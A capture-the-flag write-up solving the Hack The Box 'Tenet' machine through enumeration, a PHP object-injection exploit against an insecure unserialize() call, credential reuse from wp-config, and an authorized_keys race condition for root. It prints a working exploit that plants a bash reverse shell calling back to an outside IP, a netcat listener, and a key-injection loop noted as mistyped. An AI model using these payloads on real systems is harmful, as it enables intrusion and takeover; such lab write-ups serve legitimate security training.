# Hack The Box --- Tenet
![](images/0.png)
**Machine:** Tenet\
**Target IP:** `10.129.99.42`\
**Attacker Username:** `iamwhoiam`\
**Attacker Hostname:** `stp369`\
**Target Username:** `neil`\
**Target Hostname:** `tenet`

------------------------------------------------------------------------

## 1. Initial Enumeration
![](images/1.png)
First, I performed an Nmap scan to identify the open ports on the target
machine.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ nmap -sT -sC -sV -p- --min-rate 3000 -T4 10.129.99.42
```
![](images/2.png)
The Nmap scan revealed the following important information:

  Port   Service   Version
  ------ --------- ----------------------
  22     SSH       OpenSSH 7.6p1 Ubuntu
  80     HTTP      Apache 2.4.29

The following ports were also found to be closed:

-   53
-   443
-   4444
-   8000

Since port 80 was open, I decided to investigate the web server first.

## 2. Directory Enumeration

I used Gobuster to discover hidden directories on the web server.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ gobuster dir -u http://10.129.99.42 -w=/usr/share/wordlists/dirb/common.txt
```
![](images/3.png)
The scan revealed the following results:

-   `/wordpress` --- 301
-   `/index.html` --- 200
-   `/.hta` --- 403
-   `/.htpasswd` --- 403
-   `/.htaccess` --- 403
-   `/server-status` --- 403

After discovering the `/wordpress` directory, I proceeded to investigate
the WordPress website.

## 3. WordPress Enumeration

I opened the following URL in the browser:

``` text
http://10.129.99.42/wordpress
```

While hovering over the **Tenet** text in the footer of the WordPress
website, I discovered the hostname `tenet.htb`.

I added the target IP address and hostname to the `/etc/hosts` file on
my attacker machine.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ sudo nano /etc/hosts
```

I added the following entry to the file:

``` text
10.129.99.42 tenet.htb
```

Now, I could also access the WordPress website using the hostname:

``` text
http://tenet.htb/wordpress
```
![](images/4.png)
![](images/5.png)
![](images/6.png)
While examining the WordPress comments, I came across a hint mentioning
`sator.php` and its backup file, `sator.php.bak`.

## 4. Finding the Backup File

I created a wordlist named `words.txt` containing these two filenames.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ nano words.txt
```

I added the following entries to `words.txt`:

``` text
sator.php
sator.php.bak
```

Next, I used Feroxbuster to search for these files.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ feroxbuster --url http://10.129.99.42 -w words.txt
```
![](images/7.png)

This revealed the `sator.php.bak` file. I downloaded the backup file and
examined its source code.

**Attacker Terminal:**



### Source Code --- `sator.php.bak`
![](images/8.5.png)
``` php
<?php

class DatabaseExport
{
    public $user_file = 'users.txt';
    public $data = '';

    public function update_db()
    {
        echo '[+] Grabbing users from text file <br>';
        $this-> data = 'Success';
    }

    public function __destruct()
    {
        file_put_contents(__DIR__ . '/' . $this ->user_file, $this->data);
        echo '[] Database updated <br>';
        // echo 'Gotta get this working properly...';
    }
}

$input = $_GET['arepo'] ?? '';
$databaseupdate = unserialize($input);

$app = new DatabaseExport;
$app -> update_db();

?>
```

## 5. PHP Object Injection

After examining the source code, I identified the following important
lines:

``` php
$input = $_GET['arepo'] ?? '';
$databaseupdate = unserialize($input);
```

Here, the input received through the `arepo` GET parameter is converted
into a PHP object using `unserialize()`.

The `DatabaseExport` class also contains a `__destruct()` magic method.
This method is automatically executed when the object is destroyed.

Inside this method, the following code is used:

``` php
file_put_contents(__DIR__ . '/' . $this ->user_file, $this->data);
```

This code writes the contents of the object's `data` property to the
filename specified in its `user_file` property.

Based on this behavior, I identified a potential way to write an
arbitrary PHP file.

## 6. Creating the PHP Exploit

I created a PHP exploit file. In this file, I modified the properties of
the `DatabaseExport` object and supplied a PHP reverse shell payload.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ nano exploit.php
```
![](images/8.2.png)
### Exploit Code
![](images/8.3.png)
``` php
<?php

class DatabaseExport
{
    public $user_file = 'shell.php';
    public $data = '<?php exec("bash -c \'/bin/bash -i >& /dev/tcp/10.10.16.162/3699 0>&1\'"); ?>';

    public function __destruct()
    {
        file_put_contents(__DIR__ . '/' . $this ->user_file, $this->data);
        echo 'EXPLOITED';
    }
}

$url = 'http://10.129.99.42/sator.php?arepo=' . urlencode(serialize(new DatabaseExport));
$response = file_get_contents("$url");
$response = file_get_contents("http://10.129.99.42/shell.php");
?>
```

This exploit serializes the `DatabaseExport` object and sends it to the
target through the `arepo` GET parameter.

When the object is deserialized, its `__destruct()` method is executed,
causing the PHP payload to be written to a file.

## 7. Getting the Reverse Shell

First, I started a Netcat listener on my attacker machine.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ nc -lvnp 3699
```
![](images/8.4.png)
In another terminal, I executed the exploit.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ php exploit.php
```

Once the exploit succeeded, I received a reverse shell through the
Netcat listener.

## 8. Getting User Access

After obtaining the reverse shell, I examined the WordPress
configuration file.

The WordPress configuration file was:
![](images/9.png)
``` text
wp-config.php
```

I found database credentials in this file. I then reused these
credentials to log in through SSH as the `neil` user.

After gaining SSH access, I located the user flag.

**Target Terminal:**
![](images/10.png)
``` text
neil@tenet:~$
```
![](images/11.png)
The user flag value was not provided while preparing this write-up.

## 9. Privilege Escalation --- SSH Authorized Keys
![](images/11.2.png)
After gaining access as the `neil` user, I started investigating
possible privilege escalation methods.

I generated an SSH key pair on my attacker machine using the following
command.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ ssh-keygen -f id_rsa
```
![](images/13.2.png)

The fingerprint displayed during key generation was:

``` text
SHA256:yQMSwpA3uYgoTjl46u2v5VrhO+2NpPTmNdCJ2tMmmnI iamwhoiam@stp369
```

Public key:

``` text
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIL1EtSiWW2HblblVJSQMlxpVX/WIAlCLawym0K0mlJUk iamwhoiam@stp369
```

I discovered a script named `enableSSH.sh` on the target. This script
interacts with the SSH `authorized_keys` file.

I executed the following command in the context of the `neil` user.

**Target Terminal:**

``` text
neil@tenet:~$ sudo /usr/local/bin/enableSSH.sh
```
![](images/13.1.png)

Output:

``` text
Error in adding root@ubuntu to authorized_keys file!
```

Based on the behavior of this script, I attempted a race-condition
technique to add my public key to the SSH authorized keys file.

I used the following loop in the target terminal.

**Target Terminal:**

``` text
neil@tenet:/tmp$ while true; do echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIL1EtSiWW2HblblVJSQMlxpVX/WIAlCLawym0K0mlJUk iamwhoiam@stp369" | tee /tmp/ssh-* > /dev/null;one
```
![](images/12.png)

The command ends with `one`, exactly as it appeared in my original
notes. The standard keyword used to terminate a shell loop is `done`, so
this part should be verified against the actual command executed in the
terminal.

## 10. SSH Login as Root

On my attacker machine, I changed the permissions of the private key.

**Attacker Terminal:**

``` text
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ chmod 600 id_rsa
```

Next, I attempted to gain root access through SSH.

**Attacker Terminal:**

``` text
![](images/15.png)
┌──(iamwhoiam㉿stp369)-[~/HTBlinuxMedium/tenet]
└─$ ssh -i id_rsa root@10.129.99.42
```

The SSH login was successful, and I obtained a root shell.

**Target Terminal:**

``` text
root@tenet:~#
```

## 11. Root Flag

I checked the root directory.

**Target Terminal:**

``` text
root@tenet:~# ls
root.txt
```

I then read the root flag.

``` text
root@tenet:~# cat root.txt
450f46c152dd9c6004285b0ca3cb01fd
```

**Root Flag:**

``` text
450f46c152dd9c6004285b0ca3cb01fd
```

------------------------------------------------------------------------
![](images/16.png)
## Conclusion

I started by identifying the open ports on the Tenet machine using Nmap.
I then used Gobuster and Feroxbuster to enumerate web directories and
discover backup files.

Using a hint from the WordPress comments, I discovered `sator.php.bak`.
After examining its source code, I identified the use of PHP
`unserialize()` and the `__destruct()` magic method to write files.

I used this functionality to create a PHP Object Injection exploit and
obtain a reverse shell. I then retrieved credentials from the WordPress
configuration file and used them to gain access as the `neil` user.

Finally, I explored the behavior of the `enableSSH.sh` script and
attempted a technique to add my public key to the SSH authorized keys
file, which allowed me to obtain root SSH access.

**Machine completed --- Tenet.**

